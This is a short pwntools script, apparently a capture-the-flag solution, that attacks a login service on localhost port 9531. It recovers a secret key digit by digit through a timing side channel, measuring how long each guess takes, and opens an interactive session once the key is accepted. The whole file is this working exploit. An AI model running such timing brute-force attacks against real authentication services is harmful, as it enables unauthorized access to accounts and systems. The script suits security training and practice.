from pwn import *
import time

remote = remote("localhost", 9531)

current_key = []
to_test = 0
while True:
    print(remote.recvline())
    joined = ','.join(current_key)
    if joined == '':
        joined = str(to_test)
    else:
        joined += ',' + str(to_test)
    start_time = time.perf_counter()
    print(joined)
    remote.sendline(joined)
    received = remote.recvline()
    end_time = time.perf_counter()
    time_difference = end_time - start_time # This is a seconds float
    digits_passed = int(time_difference)
    if digits_passed >= len(current_key) + 1:
        current_key.append(str(to_test))
        to_test = 0
    else:
        to_test += 1
    print(','.join(current_key))
    print(received)
    if "login key" in str(received):
        break
remote.interactive()